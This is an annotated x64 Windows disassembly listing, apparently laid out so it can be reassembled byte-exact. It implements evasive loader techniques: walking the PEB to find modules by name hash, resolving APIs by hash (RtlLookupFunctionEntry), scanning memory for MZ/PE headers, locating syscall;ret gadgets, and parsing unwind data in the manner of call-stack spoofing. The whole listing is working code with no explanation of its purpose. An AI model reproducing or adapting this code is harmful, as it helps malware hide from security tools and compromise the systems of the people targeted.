00000f94: 8b 43 1c                   mov eax, dword ptr [rbx + 0x1c]
00000f97: 4c 01 c7                   add rdi, r8
00000f9a: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
00000f9e: 8b 43 18                   mov eax, dword ptr [rbx + 0x18]
00000fa1: 85 c0                      test eax, eax
00000fa3: 75 15                      jne 0xfba
00000fa5: eb 69                      jmp 0x1010
00000fa7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000fb0: 41 83 c5 01                add r13d, 1
00000fb4: 44 39 6b 18                cmp dword ptr [rbx + 0x18], r13d
00000fb8: 76 56                      jbe 0x1010
00000fba: 45 89 ef                   mov r15d, r13d
00000fbd: 42 8b 0c bf                mov ecx, dword ptr [rdi + r15*4]
00000fc1: 4e 8d 34 21                lea r14, [rcx + r12]
00000fc5: 4c 89 f1                   mov rcx, r14
00000fc8: e8 d3 08 00 00             call 0x18a0
00000fcd: 39 f0                      cmp eax, esi
00000fcf: 75 df                      jne 0xfb0
00000fd1: 8b 4c 24 2c                mov ecx, dword ptr [rsp + 0x2c]
00000fd5: 4b 8d 04 7c                lea rax, [r12 + r15*2]
00000fd9: 8b 54 24 28                mov edx, dword ptr [rsp + 0x28]
00000fdd: 48 8b 74 24 20             mov rsi, qword ptr [rsp + 0x20]
00000fe2: 0f b7 04 08                movzx eax, word ptr [rax + rcx]
00000fe6: 49 8d 04 84                lea rax, [r12 + rax*4]
00000fea: 8b 04 10                   mov eax, dword ptr [rax + rdx]
00000fed: 8b 96 88 00 00 00          mov edx, dword ptr [rsi + 0x88]
00000ff3: 39 d0                      cmp eax, edx
00000ff5: 76 0a                      jbe 0x1001
00000ff7: 03 96 8c 00 00 00          add edx, dword ptr [rsi + 0x8c]
00000ffd: 39 d0                      cmp eax, edx
00000fff: 72 27                      jb 0x1028
00001001: 4c 01 e0                   add rax, r12
00001004: eb 0c                      jmp 0x1012
00001006: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001010: 31 c0                      xor eax, eax
00001012: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00001016: 5b                         pop rbx
00001017: 5e                         pop rsi
00001018: 5f                         pop rdi
00001019: 41 5c                      pop r12
0000101b: 41 5d                      pop r13
0000101d: 41 5e                      pop r14
0000101f: 41 5f                      pop r15
00001021: 5d                         pop rbp
00001022: c3                         ret
00001023: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001028: 4c 89 f1                   mov rcx, r14
0000102b: 4c 89 74 24 48             mov qword ptr [rsp + 0x48], r14
00001030: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00001039: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
00001042: e8 79 1b 00 00             call 0x2bc0
00001047: 48 8d 54 24 40             lea rdx, [rsp + 0x40]
0000104c: 45 31 c0                   xor r8d, r8d
0000104f: 4c 89 e1                   mov rcx, r12
00001052: 66 89 44 24 40             mov word ptr [rsp + 0x40], ax
00001057: 83 c0 01                   add eax, 1
0000105a: 4c 8d 4c 24 38             lea r9, [rsp + 0x38]
0000105f: 66 89 44 24 42             mov word ptr [rsp + 0x42], ax
00001064: 48 8b 45 10                mov rax, qword ptr [rbp + 0x10]
00001068: ff 90 d8 00 00 00          call qword ptr [rax + 0xd8]
0000106e: 48 8b 44 24 38             mov rax, qword ptr [rsp + 0x38]
00001073: eb 9d                      jmp 0x1012
00001075: 90                         nop
00001076: 90                         nop
00001077: 90                         nop
00001078: 90                         nop
00001079: 90                         nop
0000107a: 90                         nop
0000107b: 90                         nop
0000107c: 90                         nop
0000107d: 90                         nop
0000107e: 90                         nop
0000107f: 90                         nop
00001080: 48 85 c9                   test rcx, rcx
00001083: 74 7d                      je 0x1102
00001085: 56                         push rsi
00001086: 48 89 d6                   mov rsi, rdx
00001089: 48 8d 81 00 10 00 00       lea rax, [rcx + 0x1000]
00001090: 53                         push rbx
00001091: 48 63 51 3c                movsxd rdx, dword ptr [rcx + 0x3c]
00001095: 44 8b 5c 0a 1c             mov r11d, dword ptr [rdx + rcx + 0x1c]
0000109a: 49 01 c3                   add r11, rax
0000109d: 4c 39 d8                   cmp rax, r11
000010a0: 73 5b                      jae 0x10fd
000010a2: 0f b6 89 00 10 00 00       movzx ecx, byte ptr [rcx + 0x1000]
000010a9: 0f b6 16                   movzx edx, byte ptr [rsi]
000010ac: eb 0c                      jmp 0x10ba
000010ae: 66 90                      nop   ; GAS-encoding override (exact bytes)
000010b0: 41 38 d2                   cmp r10b, dl
000010b3: 74 33                      je 0x10e8
000010b5: 4c 39 d8                   cmp rax, r11
000010b8: 73 43                      jae 0x10fd
000010ba: 48 89 c3                   mov rbx, rax
000010bd: 48 83 c0 01                add rax, 1
000010c1: 41 89 ca                   mov r10d, ecx
000010c4: 0f b6 08                   movzx ecx, byte ptr [rax]
000010c7: 41 83 f8 02                cmp r8d, 2
000010cb: 75 e3                      jne 0x10b0
000010cd: 41 38 d2                   cmp r10b, dl
000010d0: 75 e3                      jne 0x10b5
000010d2: 3a 4e 01                   cmp cl, byte ptr [rsi + 1]
000010d5: 75 de                      jne 0x10b5
000010d7: 49 89 19                   mov qword ptr [r9], rbx
000010da: b8 01 00 00 00             mov eax, 1
000010df: 5b                         pop rbx
000010e0: 5e                         pop rsi
000010e1: c3                         ret
000010e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000010e8: 3a 4e 01                   cmp cl, byte ptr [rsi + 1]
000010eb: 75 c8                      jne 0x10b5
000010ed: 44 0f b6 56 02             movzx r10d, byte ptr [rsi + 2]
000010f2: 44 38 50 01                cmp byte ptr [rax + 1], r10b
000010f6: 74 df                      je 0x10d7
000010f8: 4c 39 d8                   cmp rax, r11
000010fb: 72 bd                      jb 0x10ba
000010fd: 31 c0                      xor eax, eax
000010ff: 5b                         pop rbx
00001100: 5e                         pop rsi
00001101: c3                         ret
00001102: 31 c0                      xor eax, eax
00001104: c3                         ret
00001105: 90                         nop
00001106: 90                         nop
00001107: 90                         nop
00001108: 90                         nop
00001109: 90                         nop
0000110a: 90                         nop
0000110b: 90                         nop
0000110c: 90                         nop
0000110d: 90                         nop
0000110e: 90                         nop
0000110f: 90                         nop
; --- PEB module lookup by uppercase UTF-16LE module-name hash ---
00001110: 55                         push rbp
00001111: 48 89 e5                   mov rbp, rsp
00001114: 41 55                      push r13
00001116: 41 54                      push r12
00001118: 57                         push rdi
00001119: 56                         push rsi
0000111a: 53                         push rbx
0000111b: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000111f: 48 81 ec 90 00 00 00       sub rsp, 0x90
00001126: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
0000112f: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
00001133: 4c 8b 68 10                mov r13, qword ptr [rax + 0x10]
00001137: 4d 85 ed                   test r13, r13
0000113a: 0f 84 10 01 00 00          je 0x1250
00001140: 48 89 ce                   mov rsi, rcx
00001143: 89 d3                      mov ebx, edx
00001145: 48 8d 7c 24 20             lea rdi, [rsp + 0x20]
0000114a: 45 89 c4                   mov r12d, r8d
0000114d: eb 1e                      jmp 0x116d
0000114f: 90                         nop
00001150: 4c 89 c1                   mov rcx, r8
00001153: e8 28 08 00 00             call 0x1980
00001158: 39 d8                      cmp eax, ebx
0000115a: 0f 84 ff 00 00 00          je 0x125f
00001160: 4d 8b 6d 00                mov r13, qword ptr [r13]
00001164: 4d 85 ed                   test r13, r13
00001167: 0f 84 e3 00 00 00          je 0x1250
0000116d: 49 83 7d 30 00             cmp qword ptr [r13 + 0x30], 0
00001172: 0f 84 d8 00 00 00          je 0x1250
00001178: 4d 8b 45 60                mov r8, qword ptr [r13 + 0x60]
0000117c: 4d 85 c0                   test r8, r8
0000117f: 0f 84 cb 00 00 00          je 0x1250
00001185: 85 db                      test ebx, ebx
00001187: 75 c7                      jne 0x1150
00001189: 45 0f b7 4d 58             movzx r9d, word ptr [r13 + 0x58]
0000118e: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00001197: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
000011a0: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
000011a9: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
000011b2: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
000011bb: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
000011c4: 48 c7 44 24 50 00 00 00 00 mov qword ptr [rsp + 0x50], 0
000011cd: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
000011d6: 48 c7 44 24 60 00 00 00 00 mov qword ptr [rsp + 0x60], 0
000011df: 48 c7 44 24 68 00 00 00 00 mov qword ptr [rsp + 0x68], 0
000011e8: 48 c7 44 24 70 00 00 00 00 mov qword ptr [rsp + 0x70], 0
000011f1: 48 c7 44 24 78 00 00 00 00 mov qword ptr [rsp + 0x78], 0
000011fa: c7 84 24 80 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x80], 0
00001205: 45 85 c9                   test r9d, r9d
00001208: 74 20                      je 0x122a
0000120a: 31 c9                      xor ecx, ecx
0000120c: 31 d2                      xor edx, edx
0000120e: 31 c0                      xor eax, eax
00001210: 48 63 d2                   movsxd rdx, edx
00001213: 83 c1 01                   add ecx, 1
00001216: 41 0f b6 14 10             movzx edx, byte ptr [r8 + rdx]
0000121b: 88 54 04 20                mov byte ptr [rsp + rax + 0x20], dl
0000121f: 0f b7 c1                   movzx eax, cx
00001222: 8d 14 00                   lea edx, [rax + rax]
00001225: 44 39 ca                   cmp edx, r9d
00001228: 7c e6                      jl 0x1210
0000122a: 48 89 fa                   mov rdx, rdi
0000122d: 48 89 f1                   mov rcx, rsi
00001230: e8 eb 02 00 00             call 0x1520
00001235: 85 c0                      test eax, eax
00001237: 0f 84 23 ff ff ff          je 0x1160
0000123d: 49 8b 45 30                mov rax, qword ptr [r13 + 0x30]
00001241: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00001245: 5b                         pop rbx
00001246: 5e                         pop rsi
00001247: 5f                         pop rdi
00001248: 41 5c                      pop r12
0000124a: 41 5d                      pop r13
0000124c: 5d                         pop rbp
0000124d: c3                         ret
0000124e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001250: 31 c0                      xor eax, eax
00001252: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00001256: 5b                         pop rbx
00001257: 5e                         pop rsi
00001258: 5f                         pop rdi
00001259: 41 5c                      pop r12
0000125b: 41 5d                      pop r13
0000125d: 5d                         pop rbp
0000125e: c3                         ret
0000125f: 45 85 e4                   test r12d, r12d
00001262: 74 d9                      je 0x123d
00001264: 49 8b 45 50                mov rax, qword ptr [r13 + 0x50]
00001268: eb e8                      jmp 0x1252
0000126a: 90                         nop
0000126b: 90                         nop
0000126c: 90                         nop
0000126d: 90                         nop
0000126e: 90                         nop
0000126f: 90                         nop
00001270: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
00001279: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
0000127d: eb 05                      jmp 0x1284
0000127f: 90                         nop
00001280: 48 83 e8 01                sub rax, 1
00001284: 66 81 38 4d 5a             cmp word ptr [rax], 0x5a4d   ; literal "MZ"
00001289: 75 f5                      jne 0x1280
0000128b: 48 63 50 3c                movsxd rdx, dword ptr [rax + 0x3c]
0000128f: 48 8d 4a c0                lea rcx, [rdx - 0x40]
00001293: 48 81 f9 bf 03 00 00       cmp rcx, 0x3bf
0000129a: 77 e4                      ja 0x1280
0000129c: 81 3c 10 50 45 00 00       cmp dword ptr [rax + rdx], 0x4550
000012a3: 75 db                      jne 0x1280
000012a5: c3                         ret
000012a6: 90                         nop
000012a7: 90                         nop
000012a8: 90                         nop
000012a9: 90                         nop
000012aa: 90                         nop
000012ab: 90                         nop
000012ac: 90                         nop
000012ad: 90                         nop
000012ae: 90                         nop
000012af: 90                         nop
000012b0: 55                         push rbp
000012b1: 49 89 ca                   mov r10, rcx
000012b4: 57                         push rdi
000012b5: 56                         push rsi
000012b6: 53                         push rbx
000012b7: 48 89 d3                   mov rbx, rdx
000012ba: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000012c0: 45 8b 52 08                mov r10d, dword ptr [r10 + 8]
000012c4: 49 01 da                   add r10, rbx
000012c7: 41 0f b6 3a                movzx edi, byte ptr [r10]
000012cb: 41 0f b6 52 02             movzx edx, byte ptr [r10 + 2]
000012d0: 40 c0 ef 03                shr dil, 3
000012d4: 48 89 d5                   mov rbp, rdx
000012d7: 83 e7 04                   and edi, 4
000012da: 85 d2                      test edx, edx
000012dc: 0f 84 be 00 00 00          je 0x13a0
000012e2: 45 31 db                   xor r11d, r11d
000012e5: 31 c9                      xor ecx, ecx
000012e7: eb 12                      jmp 0x12fb
000012e9: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000012f0: 41 83 c3 08                add r11d, 8
000012f4: 44 89 c9                   mov ecx, r9d
000012f7: 39 ca                      cmp edx, ecx
000012f9: 76 28                      jbe 0x1323
000012fb: 89 c8                      mov eax, ecx
000012fd: 44 8d 49 01                lea r9d, [rcx + 1]
00001301: 41 0f b6 44 42 05          movzx eax, byte ptr [r10 + rax*2 + 5]
00001307: 41 89 c0                   mov r8d, eax
0000130a: 41 c0 e8 04                shr r8b, 4
0000130e: 45 0f b6 c0                movzx r8d, r8b
00001312: 83 e0 0f                   and eax, 0xf
00001315: 74 d9                      je 0x12f0
00001317: 83 f8 04                   cmp eax, 4
0000131a: 75 24                      jne 0x1340
0000131c: 83 c1 02                   add ecx, 2
0000131f: 39 ca                      cmp edx, ecx
00001321: 77 d8                      ja 0x12fb
00001323: 40 84 ff                   test dil, dil
00001326: 74 66                      je 0x138e
00001328: 48 8d 4c 2d 04             lea rcx, [rbp + rbp + 4]
0000132d: 40 f6 c5 01                test bpl, 1
00001331: 74 08                      je 0x133b
00001333: 83 c2 01                   add edx, 1
00001336: 48 8d 4c 12 04             lea rcx, [rdx + rdx + 4]
0000133b: 49 01 ca                   add r10, rcx
0000133e: eb 80                      jmp 0x12c0
00001340: 83 f8 02                   cmp eax, 2
00001343: 75 0a                      jne 0x134f
00001345: 47 8d 5c c3 08             lea r11d, [r11 + r8*8 + 8]
0000134a: 44 89 c9                   mov ecx, r9d
0000134d: eb a8                      jmp 0x12f7
0000134f: 83 f8 01                   cmp eax, 1
00001352: 75 f6                      jne 0x134a
00001354: 44 89 c8                   mov eax, r9d
00001357: 41 0f b7 74 42 04          movzx esi, word ptr [r10 + rax*2 + 4]
0000135d: 45 85 c0                   test r8d, r8d
00001360: 75 16                      jne 0x1378
00001362: 8d 04 f5 00 00 00 00       lea eax, [rsi*8]
00001369: 41 01 c3                   add r11d, eax
0000136c: 41 8d 49 01                lea ecx, [r9 + 1]
00001370: eb 85                      jmp 0x12f7
00001372: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001378: 8d 41 02                   lea eax, [rcx + 2]
0000137b: 49 89 c1                   mov r9, rax
0000137e: 41 0f b7 44 42 04          movzx eax, word ptr [r10 + rax*2 + 4]
00001384: c1 e0 10                   shl eax, 0x10
00001387: 01 f0                      add eax, esi
00001389: eb de                      jmp 0x1369
0000138b: 45 31 db                   xor r11d, r11d
0000138e: 5b                         pop rbx
0000138f: 44 89 d8                   mov eax, r11d
00001392: 5e                         pop rsi
00001393: 5f                         pop rdi
00001394: 5d                         pop rbp
00001395: c3                         ret
00001396: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
000013a0: 40 84 ff                   test dil, dil
000013a3: 74 e6                      je 0x138b
000013a5: b9 04 00 00 00             mov ecx, 4
000013aa: eb 8f                      jmp 0x133b
000013ac: 90                         nop
000013ad: 90                         nop
000013ae: 90                         nop
000013af: 90                         nop
000013b0: 44 0f b6 01                movzx r8d, byte ptr [rcx]
000013b4: 41 81 f8 cc 00 00 00       cmp r8d, 0xcc
000013bb: 74 53                      je 0x1410
000013bd: 41 81 f8 c3 00 00 00       cmp r8d, 0xc3
000013c4: 75 1f                      jne 0x13e5
000013c6: eb 48                      jmp 0x1410
000013c8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000013d0: 48 83 c1 01                add rcx, 1
000013d4: 3d c3 00 00 00             cmp eax, 0xc3
000013d9: 74 35                      je 0x1410
000013db: 3d cc 00 00 00             cmp eax, 0xcc
000013e0: 74 2e                      je 0x1410
000013e2: 41 89 c0                   mov r8d, eax
000013e5: 41 81 f8 e8 00 00 00       cmp r8d, 0xe8
000013ec: 74 2a                      je 0x1418
000013ee: 0f b6 41 01                movzx eax, byte ptr [rcx + 1]
000013f2: 89 c2                      mov edx, eax
000013f4: 41 81 f8 ff 00 00 00       cmp r8d, 0xff
000013fb: 75 d3                      jne 0x13d0
000013fd: 3c 15                      cmp al, 0x15
000013ff: 74 1c                      je 0x141d
00001401: 83 e2 fd                   and edx, 0xfffffffd
00001404: 80 fa d0                   cmp dl, 0xd0
00001407: 75 c7                      jne 0x13d0
00001409: 48 8d 41 02                lea rax, [rcx + 2]
0000140d: c3                         ret
0000140e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001410: 31 c0                      xor eax, eax
00001412: c3                         ret
00001413: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001418: 48 8d 41 05                lea rax, [rcx + 5]
0000141c: c3                         ret
0000141d: 48 8d 41 06                lea rax, [rcx + 6]
00001421: c3                         ret
00001422: 90                         nop
00001423: 90                         nop
00001424: 90                         nop
00001425: 90                         nop
00001426: 90                         nop
00001427: 90                         nop
00001428: 90                         nop
00001429: 90                         nop
0000142a: 90                         nop
0000142b: 90                         nop
0000142c: 90                         nop
0000142d: 90                         nop
0000142e: 90                         nop
0000142f: 90                         nop
00001430: 48 8d 41 14                lea rax, [rcx + 0x14]
00001434: eb 13                      jmp 0x1449
00001436: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001440: 48 83 c1 01                add rcx, 1
00001444: 48 39 c8                   cmp rax, rcx
00001447: 74 17                      je 0x1460
00001449: 80 39 0f                   cmp byte ptr [rcx], 0xf
0000144c: 75 f2                      jne 0x1440
0000144e: 80 79 01 05                cmp byte ptr [rcx + 1], 5
00001452: 75 ec                      jne 0x1440
00001454: 80 79 02 c3                cmp byte ptr [rcx + 2], 0xc3
00001458: 75 e6                      jne 0x1440
0000145a: 48 89 c8                   mov rax, rcx
0000145d: c3                         ret
0000145e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001460: 31 c0                      xor eax, eax
00001462: c3                         ret
00001463: 90                         nop
00001464: 90                         nop
00001465: 90                         nop
00001466: 90                         nop
00001467: 90                         nop
00001468: 90                         nop
00001469: 90                         nop
0000146a: 90                         nop
0000146b: 90                         nop
0000146c: 90                         nop
0000146d: 90                         nop
0000146e: 90                         nop
0000146f: 90                         nop
00001470: 65 48 8b 04 25 00 01 00 00 mov rax, qword ptr gs:[0x100]
00001479: 48 85 c0                   test rax, rax
0000147c: 0f 95 c0                   setne al
0000147f: 0f b6 c0                   movzx eax, al
00001482: c3                         ret
00001483: 90                         nop
00001484: 90                         nop
00001485: 90                         nop
00001486: 90                         nop
00001487: 90                         nop
00001488: 90                         nop
00001489: 90                         nop
0000148a: 90                         nop
0000148b: 90                         nop
0000148c: 90                         nop
0000148d: 90                         nop
0000148e: 90                         nop
0000148f: 90                         nop
00001490: 48 85 d2                   test rdx, rdx
00001493: 74 0b                      je 0x14a0
00001495: e9 16 00 00 00             jmp 0x14b0   ; GAS-encoding override (exact bytes)
0000149a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000014a0: 31 c0                      xor eax, eax
000014a2: c3                         ret
000014a3: 90                         nop
000014a4: 90                         nop
000014a5: 90                         nop
000014a6: 90                         nop
000014a7: 90                         nop
000014a8: 90                         nop
000014a9: 90                         nop
000014aa: 90                         nop
000014ab: 90                         nop
000014ac: 90                         nop
000014ad: 90                         nop
000014ae: 90                         nop
000014af: 90                         nop
000014b0: 41 54                      push r12
000014b2: 49 89 d4                   mov r12, rdx
000014b5: 53                         push rbx
000014b6: 48 83 ec 38                sub rsp, 0x38
000014ba: 48 8b 81 e8 00 00 00       mov rax, qword ptr [rcx + 0xe8]
000014c1: 48 85 c0                   test rax, rax
000014c4: 74 3a                      je 0x1500
000014c6: 4c 89 e1                   mov rcx, r12
000014c9: 48 8d 54 24 28             lea rdx, [rsp + 0x28]
000014ce: 45 31 c0                   xor r8d, r8d
000014d1: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
000014da: ff d0                      call rax
000014dc: 48 89 c1                   mov rcx, rax
000014df: 31 c0                      xor eax, eax
000014e1: 48 85 c9                   test rcx, rcx
000014e4: 74 0a                      je 0x14f0
000014e6: 48 8b 54 24 28             mov rdx, qword ptr [rsp + 0x28]
000014eb: e8 c0 fd ff ff             call 0x12b0
000014f0: 48 83 c4 38                add rsp, 0x38
000014f4: 5b                         pop rbx
000014f5: 41 5c                      pop r12
000014f7: c3                         ret
000014f8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001500: 4c 8b 01                   mov r8, qword ptr [rcx]
00001503: ba 57 ba 75 57             mov edx, 0x5775ba57   ; API hash 0x5775ba57 -> RtlLookupFunctionEntry
00001508: 48 89 cb                   mov rbx, rcx
0000150b: e8 40 fa ff ff             call 0xf50
00001510: 48 89 83 e8 00 00 00       mov qword ptr [rbx + 0xe8], rax
00001517: eb ad                      jmp 0x14c6
00001519: 90                         nop
0000151a: 90                         nop
0000151b: 90                         nop
0000151c: 90                         nop
0000151d: 90                         nop
0000151e: 90                         nop
0000151f: 90                         nop
00001520: 48 85 c9                   test rcx, rcx
00001523: 0f 84 e7 01 00 00          je 0x1710
00001529: 48 85 d2                   test rdx, rdx
0000152c: 0f 84 de 01 00 00          je 0x1710
00001532: 55                         push rbp
00001533: 45 31 c9                   xor r9d, r9d
00001536: 48 89 e5                   mov rbp, rsp
00001539: 57                         push rdi
0000153a: 56                         push rsi
0000153b: 53                         push rbx
0000153c: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00001540: 48 81 ec e0 00 00 00       sub rsp, 0xe0
00001547: 0f b6 01                   movzx eax, byte ptr [rcx]
0000154a: 84 c0                      test al, al
0000154c: 0f 84 ce 01 00 00          je 0x1720
00001552: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001558: 49 83 c1 01                add r9, 1
0000155c: 42 80 3c 09 00             cmp byte ptr [rcx + r9], 0
00001561: 75 f5                      jne 0x1558
00001563: 44 0f b6 02                movzx r8d, byte ptr [rdx]
00001567: 49 63 f1                   movsxd rsi, r9d
0000156a: 45 84 c0                   test r8b, r8b
0000156d: 0f 84 cd 01 00 00          je 0x1740
00001573: 45 31 c9                   xor r9d, r9d
00001576: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001580: 49 83 c1 01                add r9, 1
00001584: 42 80 3c 0a 00             cmp byte ptr [rdx + r9], 0
00001589: 75 f5                      jne 0x1580
0000158b: 45 89 ca                   mov r10d, r9d
0000158e: 49 89 e3                   mov r11, rsp
00001591: 85 f6                      test esi, esi
00001593: 7e 2a                      jle 0x15bf
00001595: 45 31 c9                   xor r9d, r9d
00001598: 49 89 e3                   mov r11, rsp
0000159b: eb 08                      jmp 0x15a5
0000159d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000015a0: 42 0f b6 04 09             movzx eax, byte ptr [rcx + r9]
000015a5: 8d 78 bf                   lea edi, [rax - 0x41]
000015a8: 8d 58 20                   lea ebx, [rax + 0x20]
000015ab: 40 80 ff 1a                cmp dil, 0x1a
000015af: 0f 42 c3                   cmovb eax, ebx
000015b2: 43 88 04 0b                mov byte ptr [r11 + r9], al
000015b6: 49 83 c1 01                add r9, 1
000015ba: 44 39 ce                   cmp esi, r9d
000015bd: 7f e1                      jg 0x15a0
000015bf: 45 85 d2                   test r10d, r10d
000015c2: 0f 8e 88 01 00 00          jle 0x1750
000015c8: 41 8d 7a ff                lea edi, [r10 - 1]
000015cc: 31 c0                      xor eax, eax
000015ce: 48 8d 5c 24 70             lea rbx, [rsp + 0x70]
000015d3: eb 0c                      jmp 0x15e1
000015d5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000015d8: 44 0f b6 44 02 01          movzx r8d, byte ptr [rdx + rax + 1]
000015de: 48 89 c8                   mov rax, rcx
000015e1: 45 8d 48 bf                lea r9d, [r8 - 0x41]
000015e5: 41 8d 48 20                lea ecx, [r8 + 0x20]
000015e9: 41 80 f9 1a                cmp r9b, 0x1a
000015ed: 44 0f 42 c1                cmovb r8d, ecx
000015f1: 48 8d 48 01                lea rcx, [rax + 1]
000015f5: 44 88 04 03                mov byte ptr [rbx + rax], r8b
000015f9: 48 39 c7                   cmp rdi, rax
000015fc: 75 da                      jne 0x15d8
000015fe: 4d 63 ca                   movsxd r9, r10d
00001601: c6 04 34 00                mov byte ptr [rsp + rsi], 0
00001605: 48 89 d9                   mov rcx, rbx
00001608: 4c 89 da                   mov rdx, r11
0000160b: 42 c6 44 0c 70 00          mov byte ptr [rsp + r9 + 0x70], 0
00001611: eb 0e                      jmp 0x1621
00001613: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001618: 44 38 c0                   cmp al, r8b
0000161b: 0f 85 cf 00 00 00          jne 0x16f0
00001621: 0f b6 02                   movzx eax, byte ptr [rdx]
00001624: 48 83 c2 01                add rdx, 1
00001628: 48 83 c1 01                add rcx, 1
0000162c: 44 0f b6 41 ff             movzx r8d, byte ptr [rcx - 1]
00001631: 84 c0                      test al, al
00001633: 75 e3                      jne 0x1618
00001635: 41 0f b6 c0                movzx eax, r8b
00001639: f7 d8                      neg eax
0000163b: 41 b9 01 00 00 00          mov r9d, 1
00001641: 85 c0                      test eax, eax
00001643: 74 5d                      je 0x16a2
00001645: 44 0f b6 44 24 70          movzx r8d, byte ptr [rsp + 0x70]
0000164b: 45 84 c0                   test r8b, r8b
0000164e: 74 52                      je 0x16a2
00001650: 44 0f b6 14 24             movzx r10d, byte ptr [rsp]
00001655: 45 84 d2                   test r10b, r10b
00001658: 74 48                      je 0x16a2
0000165a: 44 89 d0                   mov eax, r10d
0000165d: 4d 89 d9                   mov r9, r11
00001660: eb 13                      jmp 0x1675
00001662: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001668: 41 0f b6 41 01             movzx eax, byte ptr [r9 + 1]
0000166d: 49 83 c1 01                add r9, 1
00001671: 84 c0                      test al, al
00001673: 74 49                      je 0x16be
00001675: 41 38 c0                   cmp r8b, al
00001678: 75 ee                      jne 0x1668
0000167a: 4c 89 c8                   mov rax, r9
0000167d: 44 89 c1                   mov ecx, r8d
00001680: 48 89 da                   mov rdx, rbx
00001683: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001688: 48 83 c0 01                add rax, 1
0000168c: 48 83 c2 01                add rdx, 1
00001690: 38 48 ff                   cmp byte ptr [rax - 1], cl
00001693: 75 d3                      jne 0x1668
00001695: 0f b6 0a                   movzx ecx, byte ptr [rdx]
00001698: 84 c9                      test cl, cl
0000169a: 75 ec                      jne 0x1688
0000169c: 41 b9 01 00 00 00          mov r9d, 1
000016a2: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000016a6: 44 89 c8                   mov eax, r9d
000016a9: 5b                         pop rbx
000016aa: 5e                         pop rsi
000016ab: 5f                         pop rdi
000016ac: 5d                         pop rbp
000016ad: c3                         ret
000016ae: 66 90                      nop   ; GAS-encoding override (exact bytes)
000016b0: 44 0f b6 43 01             movzx r8d, byte ptr [rbx + 1]
000016b5: 48 83 c3 01                add rbx, 1
000016b9: 45 84 c0                   test r8b, r8b
000016bc: 74 3a                      je 0x16f8
000016be: 45 38 c2                   cmp r10b, r8b
000016c1: 75 ed                      jne 0x16b0
000016c3: 48 89 d8                   mov rax, rbx
000016c6: 44 89 d1                   mov ecx, r10d
000016c9: 4c 89 da                   mov rdx, r11
000016cc: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000016d0: 48 83 c0 01                add rax, 1
000016d4: 48 83 c2 01                add rdx, 1
000016d8: 38 48 ff                   cmp byte ptr [rax - 1], cl
000016db: 75 d3                      jne 0x16b0
000016dd: 0f b6 0a                   movzx ecx, byte ptr [rdx]
000016e0: 84 c9                      test cl, cl
000016e2: 75 ec                      jne 0x16d0
000016e4: eb b6                      jmp 0x169c
000016e6: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
000016f0: 44 29 c0                   sub eax, r8d
000016f3: e9 43 ff ff ff             jmp 0x163b
000016f8: 48 8d 65 e8                lea rsp, [rbp - 0x18]
000016fc: 45 31 c9                   xor r9d, r9d
000016ff: 5b                         pop rbx
00001700: 44 89 c8                   mov eax, r9d
00001703: 5e                         pop rsi
